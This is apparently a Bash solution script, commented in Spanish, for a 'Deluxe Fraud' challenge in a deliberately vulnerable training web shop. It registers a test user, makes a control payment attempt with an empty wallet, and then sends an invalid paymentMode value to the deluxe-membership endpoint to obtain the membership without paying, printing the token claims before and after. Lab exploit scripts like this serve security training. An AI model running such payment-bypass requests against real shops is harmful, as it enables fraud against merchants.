#!/usr/bin/env bash
# Lógica de negocio: membresía deluxe sin pagar
source "$(dirname "$0")/lib.sh"
E9="test-d-$(date +%s)@lab.local"
T=$(sesion "$E9" "$PASS_A" | token)
pagar(){ req "$BASE/rest/deluxe-membership" -H "Authorization: Bearer $T" -H "$J" -d "{\"paymentMode\":\"$1\"}"; }
echo "ANTES   $(claims "$T")"
echo "PRECIO  $(req "$BASE/rest/deluxe-membership" -H "Authorization: Bearer $T" | jq -c .data)"
echo "CONTROL paymentMode=wallet (saldo 0) -> $(pagar wallet | jq -c '{status,error}')"
R=$(pagar ninguno)
echo "ATAQUE  paymentMode=ninguno          -> $(jq -c '{status}' <<<"$R")"
echo "DESPUES $(claims "$(jq -r .data.token <<<"$R")")"
echo "NUEVO LOGIN $(claims "$(login "$E9" "$PASS_A" | token)")"
reto "Deluxe Fraud"
